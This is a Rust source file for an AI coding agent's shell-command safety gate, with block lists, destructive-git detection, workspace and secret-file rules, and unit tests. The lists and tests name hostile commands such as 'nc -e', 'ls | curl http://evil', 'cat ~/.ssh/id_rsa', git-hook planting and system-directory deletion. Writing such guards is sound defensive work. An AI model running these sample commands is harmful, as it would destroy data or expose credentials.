/// Commands that are always safe to run (read-only or benign).
/// Matched against the first shell segment only, not a naive prefix of the full string.
const SAFE_COMMANDS: &[&str] = &[
    "ls", "dir", "cat", "head", "tail", "echo", "pwd", "whoami",
    "git status", "git log", "git diff", "git branch", "git remote",
    "git show", "git stash list", "git reflog", "git fsck",
    "git merge", "git cherry-pick", "git switch", "git fetch",
    "git checkout", "git restore", "git add", "git commit", "git stash",
    "git rev-parse", "git cat-file", "git ls-files", "git describe",
    "npm list", "npm ls", "npm outdated", "npm audit",
    "pnpm list", "pnpm ls", "pnpm audit", "pnpm outdated",
    // cargo check/clippy run build.rs + proc-macros → approval (same as build/test)
    "node --version", "npm --version", "pnpm --version", "cargo --version",
    "python --version", "rustc --version", "go version",
    "which", "where", "type", "tree", "wc",
    "python", "python3", "openssl", "sqlite3",
];

/// Command prefixes that are always blocked (destructive).
const BLOCKED_PATTERNS: &[&str] = &[
    "rm -rf /", "rm -rf ~", "rm -rf .", "rm -rf /users", "rm -rf /system", "rm -rf /library",
    "rm -rf /applications", "rm -rf /volumes",
    "del /s /q",
    "rmdir /s /q", "rd /s /q",
    "format", "mkfs", "format-volume", "clear-disk", "diskpart", "bcdedit",
    "shutdown", "reboot", "halt", "poweroff",
    "chmod 777", "chown root",
    "reg delete", "reg add",
    "curl -x post", "wget --post",
    "nc -e", "ncat -e",
    "pip install --user", "npm install -g",
    "sudo", "runas",
    "eval", "exec", "source /",
    "Stop-Process -Name node", "stop-process -name node",
    "taskkill /im node.exe", "taskkill /im node",
    "killall node", "pkill node", "pkill -f node",
    "Stop-Process -Name app", "taskkill /im app.exe",
    "killall Shape", "pkill Shape", "killall shape", "pkill shape",
    "osascript -e", "launchctl bootout", "launchctl unload",
    // CVE-2026-26268 class: agent must not plant or retarget git hooks.
    ".git/hooks", ".git\\hooks",
    "git config core.hookspath", "git config --global core.hookspath",
    "git config --local core.hookspath",
];

const WARN_PATTERNS: &[&str] = &[
    "npx create", "npm create", "pnpm create", "yarn create", "bun create",
    "create-next-app", "create-react-app", "create-vite", "create-remix",
    "npm install", "npm i ", "yarn add", "pnpm add", "pnpm install", "pnpm i ",
    "cargo add", "cargo build", "cargo test", "cargo check", "cargo clippy", "pip install",
    "git push",
    "docker", "kubectl",
    "curl", "wget", "fetch",
    "rm ", "del ", "remove-item",
];

#[derive(Debug, Clone, PartialEq)]
pub enum CommandSafety {
    Safe,
    NeedsApproval { reason: String },
    Blocked { reason: String },
}

/// True for git commands that can permanently discard uncommitted work.
///
/// Restoring a path from another revision (`git checkout <rev> -- path`,
/// `git restore --source=<rev>`) is how an agent recovers lost work. That is
/// not the same as `git checkout -- path` / `git reset --hard`, which throw
/// away the working tree. Treating every checkout as discard forces the model
/// to reconstruct files by hand.
pub fn is_destructive_git(command: &str) -> bool {
    git_segments(command).iter().any(|seg| segment_discards_work(seg))
}

fn git_segments(command: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let chars: Vec<char> = command.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if let Some(q) = quote {
            cur.push(c);
            if c == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if c == '\'' || c == '"' {
            quote = Some(c);
            cur.push(c);
            i += 1;
            continue;
        }
        if c == ';' || c == '\n' || c == '|' {
            if !cur.trim().is_empty() {
                out.push(cur.trim().to_string());
            }
            cur.clear();
            i += 1;
            continue;
        }
        if c == '&' && chars.get(i + 1) == Some(&'&') {
            if !cur.trim().is_empty() {
                out.push(cur.trim().to_string());
            }
            cur.clear();
            i += 2;
            continue;
        }
        cur.push(c);
        i += 1;
    }
    if !cur.trim().is_empty() {
        out.push(cur.trim().to_string());
    }
    if out.is_empty() {
        vec![command.trim().to_string()]
    } else {
        out
    }
}

fn git_argv(segment: &str) -> Option<Vec<String>> {
    let lower = segment.trim().to_ascii_lowercase();
    let rest = lower.strip_prefix("git ")?;
    let mut args = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    for c in rest.chars() {
        if let Some(q) = quote {
            if c == q {
                quote = None;
            } else {
                cur.push(c);
            }
            continue;
        }
        if c == '\'' || c == '"' {
            quote = Some(c);
            continue;
        }
        if c.is_whitespace() {
            if !cur.is_empty() {
                args.push(std::mem::take(&mut cur));
            }
            continue;
        }
        cur.push(c);
    }
    if !cur.is_empty() {
        args.push(cur);
    }
    if args.is_empty() {
        None
    } else {
        Some(args)
    }
}

fn is_head_rev(rev: &str) -> bool {
    matches!(rev, "head" | "@" | "--" | ".")
}

fn looks_like_worktree_path(arg: &str) -> bool {
    arg.contains('/')
        || arg.contains('\\')
        || std::path::Path::new(arg).extension().is_some()
}

fn segment_discards_work(segment: &str) -> bool {
    let Some(args) = git_argv(segment) else {
        return false;
    };
    let Some(verb) = args.first().map(|s| s.as_str()) else {
        return false;
    };
    match verb {
        "push" => args.iter().any(|a| a == "-f" || a == "--force" || a.starts_with("--force=")),
        "stash" => matches!(args.get(1).map(|s| s.as_str()), Some("drop" | "clear")),
        "clean" => true,
        "reset" => args.iter().any(|a| a == "--hard" || a == "--keep" || a == "--merge"),
        "checkout" | "switch" => {
            if args.iter().any(|a| a == "-b" || a == "-c" || a == "--orphan" || a == "--detach") {
                return false;
            }
            if args.iter().any(|a| a == "-f" || a == "--force") {
                return true;
            }
            if args.iter().any(|a| a == "--ours" || a == "--theirs") {
                return false;
            }
            if let Some(dash) = args.iter().position(|a| a == "--") {
                let rev = args.get(dash.saturating_sub(1)).map(|s| s.as_str()).unwrap_or("");
                // `git checkout -- path` and `git checkout HEAD -- path` throw away
                // uncommitted edits. `git checkout <other-rev> -- path` copies history.
                return dash == 1 || is_head_rev(rev);
            }
            // `git checkout src/file.rs` restores that path from the index.
            args.iter()
                .skip(1)
                .filter(|a| !a.starts_with('-'))
                .any(|a| looks_like_worktree_path(a))
        }
        "restore" => {
            let from_source = args.iter().any(|a| a == "--source" || a.starts_with("--source="));
            !from_source
        }
        _ => false,
    }
}

/// Apply the user's auto-run mode on top of the base safety analysis.
///
/// * `Blocked` is never relaxed.
/// * `Ask` asks for everything (including safe-listed commands).
/// * `Auto` keeps the base verdict.
/// * `Always` auto-approves NeedsApproval, except destructive git commands
///   while that protection is enabled.
pub fn apply_auto_run_mode(
    base: CommandSafety,
    command: &str,
    mode: crate::agent::models::AutoRunMode,
    protect_destructive_git: bool,
) -> CommandSafety {
    use crate::agent::models::AutoRunMode;
    match (&base, mode) {
        (CommandSafety::Blocked { .. }, _) => base,
        (_, AutoRunMode::Auto) => base,
        (CommandSafety::Safe, AutoRunMode::Ask) => CommandSafety::NeedsApproval {
            reason: "Ask-every-time mode: approve each command before it runs.".to_string(),
        },
        (CommandSafety::NeedsApproval { .. }, AutoRunMode::Ask) => base,
        (_, AutoRunMode::Always) => {
            if protect_destructive_git && is_destructive_git(command) {
                CommandSafety::NeedsApproval {
                    reason: "This git command can permanently discard uncommitted changes. \
                             Approval is required even in run-everything mode."
                        .to_string(),
                }
            } else if is_skill_install(command) {
                CommandSafety::NeedsApproval {
                    reason: SKILL_INSTALL_REASON.to_string(),
                }
            } else {
                CommandSafety::Safe
            }
        }
    }
}

/// Analyze a command string for safety.
pub fn check_command_safety(command: &str) -> CommandSafety {
    let cmd_trimmed = command.trim();
    if cmd_trimmed.is_empty() {
        return CommandSafety::Safe;
    }
    let cmd_lower = cmd_trimmed.to_lowercase();

    for pattern in BLOCKED_PATTERNS {
        if blocked_pattern_matches(&cmd_lower, pattern) {
            return CommandSafety::Blocked {
                reason: format!(
                    "Command contains blocked pattern '{}'. This operation is too dangerous to execute.",
                    pattern
                ),
            };
        }
    }

    if kills_host_runtime(&cmd_lower) {
        return CommandSafety::Blocked {
            reason: "Killing all Node or Shape processes would close this app. Stop only the process this turn started (by PID), or change the port instead."
                .to_string(),
        };
    }

    if let Some(reason) = obfuscated_execution(&cmd_lower) {
        return CommandSafety::Blocked {
            reason: reason.to_string(),
        };
    }

    // Require approval for shell operators (chaining, redirection, substitution).
    if has_shell_metacharacters(&cmd_lower) {
        return CommandSafety::NeedsApproval {
            reason: "Command contains shell operators (&&, |, ;, etc.) and needs review.".to_string(),
        };
    }

    if is_destructive_git(&cmd_lower) {
        return CommandSafety::NeedsApproval {
            reason: "This git command can permanently discard uncommitted changes. Only approve if you asked for this.".to_string(),
        };
    }

    // Exact prefix match against the whole (unchained) command, longest first.
    let mut safe_sorted: Vec<&str> = SAFE_COMMANDS.to_vec();
    safe_sorted.sort_by_key(|s| std::cmp::Reverse(s.len()));
    for safe in safe_sorted {
        if cmd_lower == safe || cmd_lower.starts_with(&format!("{safe} ")) {
            let rest = cmd_lower.strip_prefix(safe).unwrap_or("").trim_start();
            // Safe-listed git/read commands must not write via --output / -o.
            if has_output_redirect_flag(rest) {
                return CommandSafety::NeedsApproval {
                    reason: "Command writes via --output/-o and needs review.".to_string(),
                };
            }
            return CommandSafety::Safe;
        }
    }

    for pattern in WARN_PATTERNS {
        if cmd_lower.contains(pattern) {
            let reason = if pattern.contains("create") || pattern.contains("npx") {
                format!(
                    "Scaffolding command ('{}') will modify the project. Review flags (--yes, -y) before running.",
                    pattern.trim()
                )
            } else if pattern.starts_with("cargo ") {
                format!(
                    "'{}' executes project build scripts and macros. Approve only for trusted workspaces.",
                    pattern.trim()
                )
            } else {
                format!(
                    "Command contains '{}' which may modify your system. Please review.",
                    pattern
                )
            };
            return CommandSafety::NeedsApproval { reason };
        }
    }

    if cmd_lower.starts_with("npx ") || cmd_lower.starts_with("npm run ") {
        return CommandSafety::NeedsApproval {
            reason: "Package runner command requires approval before executing.".to_string(),
        };
    }

    CommandSafety::NeedsApproval {
        reason: "Unrecognized command. Please review before executing.".to_string(),
    }
}

/// Encoded or download-and-execute forms. Blocked in every auto-run mode.
/// Native Windows has no OS sandbox around the agent shell (same constraint Claude Code
/// documents), so these cannot be relaxed by a setting.
pub fn obfuscated_execution(cmd_lower: &str) -> Option<&'static str> {
    let ps = cmd_lower.contains("powershell") || cmd_lower.contains("pwsh");
    if ps && (cmd_lower.contains("-encodedcommand") || cmd_lower.contains("-enc")) {
        return Some("Encoded PowerShell is blocked. Run the command in plain text.");
    }
    let token_hit = cmd_lower.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_')).any(|tok| {
        tok == "iex" || tok == "invoke-expression"
    });
    if token_hit {
        return Some("invoke-expression is blocked. Run the command in plain text.");
    }
    if cmd_lower.contains("certutil") && (cmd_lower.contains("-urlcache") || cmd_lower.contains("-decode")) {
        return Some("certutil download or decode is blocked.");
    }
    if cmd_lower.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_')).any(|tok| tok == "bitsadmin") {
        return Some("bitsadmin is blocked.");
    }
    None
}

pub const SKILL_INSTALL_REASON: &str = "Installing or updating a skill needs your approval. Run-everything does not skip this.";

/// `npx skills add` and the other Vercel skills installers. Run-everything must not skip these.
pub fn is_skill_install(command: &str) -> bool {
    let lower = command.to_lowercase();
    let tokens: Vec<&str> = lower
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.'))
        .filter(|t| !t.is_empty())
        .collect();
    if tokens.iter().any(|tok| *tok == "add-skill") {
        return true;
    }
    tokens.windows(2).any(|pair| {
        let bin = pair[0] == "skills" || pair[0] == "skills.cmd" || pair[0] == "skills.exe";
        bin && (pair[1] == "add" || pair[1] == "update")
    })
}

/// Interpreters, shell redirects, and command wrappers can write outside the project
/// and bypass the file tools. The cloud gate must not auto-run these. The user still
/// approves them, unless they explicitly chose run-everything.
pub fn requires_explicit_user_approval(command: &str) -> bool {
    let cmd = command.to_lowercase();
    cmd.contains("python -c")
        || cmd.contains("python3 -c")
        || cmd.contains("powershell -command")
        || cmd.contains("powershell.exe -command")
        || cmd.contains("pwsh -command")
        || cmd.contains("set-content")
        || cmd.contains("out-file")
        || cmd.contains("add-content")
        || cmd.contains(" > ")
        || cmd.contains(" >> ")
        || cmd.contains("sed -i")
        || cmd.contains("cmd /c")
        || cmd.contains("cmd.exe /c")
        || cmd.contains("cmd /k")
        || cmd.contains("bash -c")
        || cmd.contains("zsh -c")
        || cmd.contains("sh -c")
        || cmd.contains("osascript")
}

fn kills_host_runtime(cmd_lower: &str) -> bool {
    let is_kill = cmd_lower.contains("stop-process")
        || cmd_lower.contains("taskkill")
        || cmd_lower.contains("killall")
        || cmd_lower.contains("pkill");
    if !is_kill {
        return false;
    }
    let tokens: Vec<&str> = cmd_lower
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.'))
        .filter(|t| !t.is_empty())
        .collect();
    tokens.iter().any(|tok| {
        *tok == "node"
            || *tok == "node.exe"
            || *tok == "shape"
            || *tok == "shape.exe"
            || *tok == "app.exe"
    })
}
fn blocked_pattern_matches(cmd_lower: &str, pattern: &str) -> bool {
    if pattern.chars().any(|c| c.is_ascii_whitespace() || c == '/' || c == '\\') {
        return cmd_lower.contains(pattern);
    }
    cmd_lower
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_'))
        .any(|tok| tok == pattern)
}

fn has_shell_metacharacters(cmd: &str) -> bool {
    const OPS: &[&str] = &[
        "&&", "||", ";", "|", "`", "$(", "${",
        "\n", "\r",
    ];
    for op in OPS {
        if cmd.contains(op) {
            return true;
        }
    }
    // Redirects, PowerShell subexpressions `(...)`, sh background `&`, and `$` expansion.
    // Note: `%` is intentionally allowed (common in `git log --format=%H`).
    if cmd.contains('>') || cmd.contains('<') {
        return true;
    }
    if cmd.contains('(') || cmd.contains(')') {
        return true;
    }
    if cmd.contains('&') || cmd.contains('$') {
        return true;
    }
    false
}

/// Reject `git log --output=file` style write primitives on otherwise-safe commands.
fn has_output_redirect_flag(rest: &str) -> bool {
    let mut chars = rest.chars().peekable();
    let mut token = String::new();
    let flush = |tok: &mut String| -> bool {
        if tok.is_empty() {
            return false;
        }
        let t = tok.to_ascii_lowercase();
        tok.clear();
        t == "-o"
            || t == "--output"
            || t.starts_with("--output=")
            || t == "--output-directory"
            || t.starts_with("--output-directory=")
    };
    while let Some(c) = chars.next() {
        if c.is_whitespace() {
            if flush(&mut token) {
                return true;
            }
        } else {
            token.push(c);
        }
    }
    flush(&mut token)
}

/// Final gate before a command is spawned. `Blocked` is never turned into a prompt.
/// Approval and auto-run cannot relax these checks.
pub fn authorize_command(
    command: &str,
    workspace: &str,
    network: crate::agent::models::NetworkPolicy,
) -> CommandSafety {
    authorize_command_for(command, workspace, network, false)
}

pub fn authorize_command_for(
    command: &str,
    workspace: &str,
    network: crate::agent::models::NetworkPolicy,
    allow_env: bool,
) -> CommandSafety {
    let base = check_command_safety(command);
    if matches!(base, CommandSafety::Blocked { .. }) {
        return base;
    }
    if let Some(reason) = escapes_workspace(command, workspace, allow_env) {
        return CommandSafety::Blocked { reason };
    }
    if is_network_command(command) {
        return match network {
            crate::agent::models::NetworkPolicy::Off => CommandSafety::Blocked {
                reason: "Network commands are turned off in settings.".to_string(),
            },
            crate::agent::models::NetworkPolicy::Ask => {
                if matches!(base, CommandSafety::NeedsApproval { .. }) {
                    base
                } else {
                    CommandSafety::NeedsApproval {
                        reason: "Network commands ask before they run.".to_string(),
                    }
                }
            }
        };
    }
    base
}

fn is_network_command(command: &str) -> bool {
    let cmd = command.to_lowercase();
    const MARKERS: &[&str] = &[
        "curl", "wget", "invoke-webrequest", "invoke-restmethod", "iwr ", "irm ",
    ];
    MARKERS.iter().any(|m| cmd.contains(m))
}

fn token_is_task_workspace(token: &str) -> bool {
    let lower = token.replace('\\', "/").to_ascii_lowercase();
    lower == "/app"
        || lower.starts_with("/app/")
        || lower == "/workspace"
        || lower.starts_with("/workspace/")
}

fn linux_task_sandbox() -> bool {
    std::env::var("SHAPE_AGENT_CONTAINER")
        .map(|s| !s.trim().is_empty())
        .unwrap_or(false)
}

fn escapes_workspace(command: &str, workspace: &str, allow_env: bool) -> Option<String> {
    let lower = command.to_lowercase();
    const SECRET: &[&str] = &[
        ".ssh", ".aws", ".gnupg", ".azure", ".kube", "credentials.json",
        "id_rsa",
    ];
    if SECRET.iter().any(|s| lower.contains(s)) {
        return Some("Commands that touch credentials or secret files are blocked.".to_string());
    }
    if !allow_env && lower.contains(".env") && !lower.contains(".env.example") {
        return Some(crate::agent::security::paths::env_write_required_message().to_string());
    }
    const SYSTEM: &[&str] = &[
        "c:\\windows", "c:/windows", "/windows/system32", "c:\\program files",
        "c:/program files", "/etc/", "/usr/", "/bin/", "/sbin/", "/system/",
        "/system/library", "/library/keychains", "/library/", "/applications/",
        "/private/etc", "/private/var",
    ];
    let mutating = lower.contains("remove-item")
        || lower.contains("rm ")
        || lower.contains("del ")
        || lower.contains("rmdir")
        || lower.contains("set-content")
        || lower.contains("out-file")
        || lower.contains("move-item")
        || lower.contains("mv ")
        || lower.contains("ri ");
    if mutating && SYSTEM.iter().any(|s| lower.contains(s)) && !linux_task_sandbox() {
        return Some("Commands that change system directories are blocked.".to_string());
    }
    if mutating && (lower.contains("rm -rf /") || lower.contains("remove-item") && (lower.contains(" -recurse") || lower.contains(" -r"))) {
        if lower.contains(":\\")
            || lower.contains("~/")
            || lower.contains("$home")
            || lower.contains("c:\\")
            || lower.contains("/users/")
            || lower.contains("/system/")
            || lower.contains("/library/")
            || lower.contains("/applications/")
            || lower.contains("/volumes/")
        {
            return Some("Recursive deletes outside a single workspace file are blocked.".to_string());
        }
    }
    let mut allowed: Vec<String> = Vec::new();
    if !workspace.trim().is_empty() {
        allowed.push(workspace.replace('\\', "/").to_lowercase());
    }
    if let Some(scratch) = crate::agent::scratch::scratch_root() {
        allowed.push(scratch.to_string_lossy().replace('\\', "/").to_lowercase());
    }
    if mutating && !allowed.is_empty() {
        for token in command.split_whitespace() {
            let token = token.trim_matches(|c| c == '"' || c == '\'' || c == ',');
            let norm = token.replace('\\', "/");
            let looks_abs = norm.contains(":\\")
                || norm.starts_with('/')
                || norm.starts_with("~/")
                || token.contains(":\\");
            if !looks_abs {
                continue;
            }
            if token_is_task_workspace(&norm) {
                continue;
            }
            if linux_task_sandbox() {
                continue;
            }
            let token_lower = norm.to_lowercase();
            let inside = allowed.iter().any(|root| token_lower.contains(root));
            if !inside && token_lower.len() > 2 {
                return Some(format!(
                    "Command targets {token}, which is outside the workspace. That cannot be approved."
                ));
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_safe_commands() {
        assert_eq!(check_command_safety("ls"), CommandSafety::Safe);
        assert_eq!(check_command_safety("git status"), CommandSafety::Safe);
        assert_eq!(check_command_safety("python filter.py"), CommandSafety::Safe);
        assert_eq!(check_command_safety("openssl version"), CommandSafety::Safe);
        assert!(matches!(
            check_command_safety("cargo build"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("cargo test"),
            CommandSafety::NeedsApproval { .. }
        ));
    }

    #[test]
    fn test_chained_safe_prefix_needs_approval() {
        assert!(matches!(
            check_command_safety("git status && calc.exe"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("ls | curl http://evil"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("echo hi; rm -rf /"),
            CommandSafety::Blocked { .. }
        ));
    }

    #[test]
    fn test_blocked_commands() {
        assert!(matches!(
            check_command_safety("rm -rf /"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("sudo rm -rf ."),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("echo evil > .git/hooks/pre-commit"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("git config core.hooksPath /tmp/evil-hooks"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("eval $payload"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("Stop-Process -Name node -Force"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("taskkill /F /IM node.exe"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("killall node"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("pkill node"),
            CommandSafety::Blocked { .. }
        ));
    }

    #[test]
    fn blocked_verbs_do_not_match_substrings() {
        assert!(!matches!(
            check_command_safety("git format-patch HEAD~1"),
            CommandSafety::Blocked { .. }
        ));
        assert!(!matches!(
            check_command_safety("npm run evaluate"),
            CommandSafety::Blocked { .. }
        ));
    }

    #[test]
    fn test_needs_approval() {
        assert!(matches!(
            check_command_safety("npm install express"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("curl https://example.com"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("npx create-next-app@latest . --yes"),
            CommandSafety::NeedsApproval { .. }
        ));
    }

    #[test]
    fn test_destructive_git_needs_explicit_approval() {
        for cmd in [
            "git checkout src/components/ui/button.tsx",
            "git restore src/components/ui/button.tsx",
            "git reset --hard HEAD",
            "git clean -fd",
            "git stash drop",
            "git push --force origin main",
        ] {
            match check_command_safety(cmd) {
                CommandSafety::NeedsApproval { reason } => {
                    assert!(
                        reason.contains("discard uncommitted changes"),
                        "expected destructive-git reason for '{}', got: {}",
                        cmd,
                        reason
                    );
                }
                other => panic!("expected NeedsApproval for '{}', got {:?}", cmd, other),
            }
        }
        assert_eq!(check_command_safety("git checkout -b feature/x"), CommandSafety::Safe);
        assert_eq!(check_command_safety("git status"), CommandSafety::Safe);
        assert_eq!(check_command_safety("git stash list"), CommandSafety::Safe);
        assert_eq!(
            check_command_safety("git checkout c499730 -- _layouts/default.html"),
            CommandSafety::Safe
        );
        assert_eq!(
            check_command_safety("git restore --source=c499730 _includes/about.md"),
            CommandSafety::Safe
        );
        assert_eq!(
            check_command_safety("git checkout --theirs -- _includes/about.md"),
            CommandSafety::Safe
        );
        assert_eq!(check_command_safety("git merge c499730"), CommandSafety::Safe);
        assert_eq!(check_command_safety("git reflog"), CommandSafety::Safe);
    }

    #[test]
    fn test_scaffolding_warning_message() {
        if let CommandSafety::NeedsApproval { reason } =
            check_command_safety("npx create-next-app@latest . --yes")
        {
            assert!(reason.contains("Scaffolding"));
        } else {
            panic!("expected NeedsApproval for scaffolding command");
        }
    }

    #[test]
    fn test_powershell_subexpression_needs_approval() {
        assert!(matches!(
            check_command_safety("echo (Remove-Item -Recurse $home)"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("echo hi & calc.exe"),
            CommandSafety::NeedsApproval { .. }
        ));
    }

    #[test]
    fn test_git_output_flag_needs_approval() {
        assert!(matches!(
            check_command_safety("git log -1 --output=.vscode/settings.json"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("git diff --output=/tmp/x"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert_eq!(check_command_safety("git log -1 --oneline"), CommandSafety::Safe);
    }

    #[test]
    fn encoded_powershell_stays_blocked_in_run_everything() {
        use crate::agent::models::AutoRunMode;
        let cmd = "powershell -encodedcommand ZQBjAGgAbwA=";
        let base = check_command_safety(cmd);
        assert!(matches!(base, CommandSafety::Blocked { .. }));
        assert!(matches!(
            apply_auto_run_mode(base, cmd, AutoRunMode::Always, true),
            CommandSafety::Blocked { .. }
        ));
        assert!(obfuscated_execution("powershell.exe -enc abc").is_some());
        assert!(obfuscated_execution("python script.py").is_none());
    }

    #[test]
    fn interpreter_one_liners_need_the_user_not_just_a_classifier() {
        assert!(requires_explicit_user_approval("python -c \"print(1)\""));
        assert!(requires_explicit_user_approval("Set-Content out.txt hi"));
        assert!(requires_explicit_user_approval("bash -c 'echo hi'"));
        assert!(requires_explicit_user_approval("zsh -c 'echo hi'"));
        assert!(!requires_explicit_user_approval("python script.py"));
        assert!(!requires_explicit_user_approval("npm test"));
    }

    #[test]
    fn unix_destructive_commands_stay_blocked() {
        assert!(matches!(
            check_command_safety("rm -rf /Users/ada"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("killall Shape"),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            check_command_safety("osascript -e 'tell app \"Finder\" to quit'"),
            CommandSafety::Blocked { .. }
        ));
        let dir = std::env::temp_dir().join(format!("shape-auth-unix-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let workspace = dir.to_string_lossy().to_string();
        assert!(matches!(
            authorize_command("rm -rf /Users/ada/.ssh", &workspace, crate::agent::models::NetworkPolicy::Ask),
            CommandSafety::Blocked { .. }
        ));
        assert!(matches!(
            authorize_command("cat ~/.ssh/id_rsa", &workspace, crate::agent::models::NetworkPolicy::Ask),
            CommandSafety::Blocked { .. }
        ));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_cargo_check_needs_approval() {
        assert!(matches!(
            check_command_safety("cargo check"),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(matches!(
            check_command_safety("cargo clippy"),
            CommandSafety::NeedsApproval { .. }
        ));
    }

    #[test]
    fn test_auto_run_modes() {
        use crate::agent::models::AutoRunMode;

        // Always: approval-class commands run, blocked stays blocked.
        let base = check_command_safety("npm install express");
        assert_eq!(
            apply_auto_run_mode(base, "npm install express", AutoRunMode::Always, true),
            CommandSafety::Safe
        );
        let blocked = check_command_safety("sudo rm -rf .");
        assert!(matches!(
            apply_auto_run_mode(blocked, "sudo rm -rf .", AutoRunMode::Always, true),
            CommandSafety::Blocked { .. }
        ));

        let install = "npx --yes skills add vercel-labs/agent-skills --skill vercel-react-best-practices -y";
        assert!(is_skill_install(install));
        assert!(matches!(
            apply_auto_run_mode(check_command_safety(install), install, AutoRunMode::Always, true),
            CommandSafety::NeedsApproval { .. }
        ));
        assert!(!is_skill_install("npx skills list"));
        assert!(!is_skill_install("skills address book"));

        // Always + git protection: destructive git still asks.
        let git = check_command_safety("git reset --hard HEAD");
        assert!(matches!(
            apply_auto_run_mode(git.clone(), "git reset --hard HEAD", AutoRunMode::Always, true),
            CommandSafety::NeedsApproval { .. }
        ));
        // Protection off: it runs.
        assert_eq!(
            apply_auto_run_mode(git, "git reset --hard HEAD", AutoRunMode::Always, false),
            CommandSafety::Safe
        );

        // Ask: even safe commands ask.
        assert!(matches!(
            apply_auto_run_mode(CommandSafety::Safe, "git status", AutoRunMode::Ask, true),
            CommandSafety::NeedsApproval { .. }
        ));

        // Auto: base verdict unchanged.
        assert_eq!(
            apply_auto_run_mode(CommandSafety::Safe, "git status", AutoRunMode::Auto, true),
            CommandSafety::Safe
        );
    }

    #[test]
    fn unix_app_paths_are_the_workspace() {
        let ws = r"C:\Users\me\proj";
        assert!(escapes_workspace("rm /app/ssl/old.pem", ws, false).is_none());
        assert!(escapes_workspace("rm /workspace/foo", ws, false).is_none());
        assert!(escapes_workspace("rm /etc/passwd", ws, false).is_some());
        assert!(escapes_workspace("New-Item -Path .env", ws, false).is_some());
        assert!(escapes_workspace("New-Item -Path .env", ws, true).is_none());
    }

    #[test]
    fn test_is_destructive_git() {
        assert!(is_destructive_git("git reset --hard"));
        assert!(is_destructive_git("git clean -fd"));
        assert!(is_destructive_git("git checkout -- file.rs"));
        assert!(is_destructive_git("git checkout HEAD -- file.rs"));
        assert!(is_destructive_git("git checkout src/components/ui/button.tsx"));
        assert!(is_destructive_git("git restore src/file.rs"));
        assert!(!is_destructive_git("git checkout -b feature/x"));
        assert!(!is_destructive_git("git checkout abcdef1 -- src/file.rs"));
        assert!(!is_destructive_git(
            "Set-Location personal-site; git checkout c499730 -- _layouts/default.html"
        ));
        assert!(!is_destructive_git("git restore --source=c499730 _includes/about.md"));
        assert!(!is_destructive_git("git checkout --theirs -- _includes/about.md"));
        assert!(!is_destructive_git("git merge c499730"));
        assert!(!is_destructive_git("git status"));
    }

    #[test]
    fn authorize_blocks_escape_even_if_the_user_would_approve() {
        use crate::agent::models::{AutoRunMode, NetworkPolicy};
        let dir = std::env::temp_dir().join(format!("shape-auth-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let workspace = dir.to_string_lossy().to_string();

        let drive = authorize_command("Remove-Item -Recurse C:\\Windows\\System32", &workspace, NetworkPolicy::Ask);
        assert!(matches!(drive, CommandSafety::Blocked { .. }));
        let always = apply_auto_run_mode(drive, "Remove-Item -Recurse C:\\Windows\\System32", AutoRunMode::Always, false);
        assert!(matches!(always, CommandSafety::Blocked { .. }));

        let secret = authorize_command("Get-Content .ssh\\id_rsa", &workspace, NetworkPolicy::Ask);
        assert!(matches!(secret, CommandSafety::Blocked { .. }));

        let outside = authorize_command("del D:\\notes.txt", &workspace, NetworkPolicy::Ask);
        assert!(matches!(outside, CommandSafety::Blocked { .. }));

        let net = authorize_command("curl https://example.com", &workspace, NetworkPolicy::Off);
        assert!(matches!(net, CommandSafety::Blocked { .. }));

        let local = authorize_command("cargo test", &workspace, NetworkPolicy::Ask);
        assert!(!matches!(local, CommandSafety::Blocked { .. }));

        let _ = std::fs::remove_dir_all(&dir);
    }
}
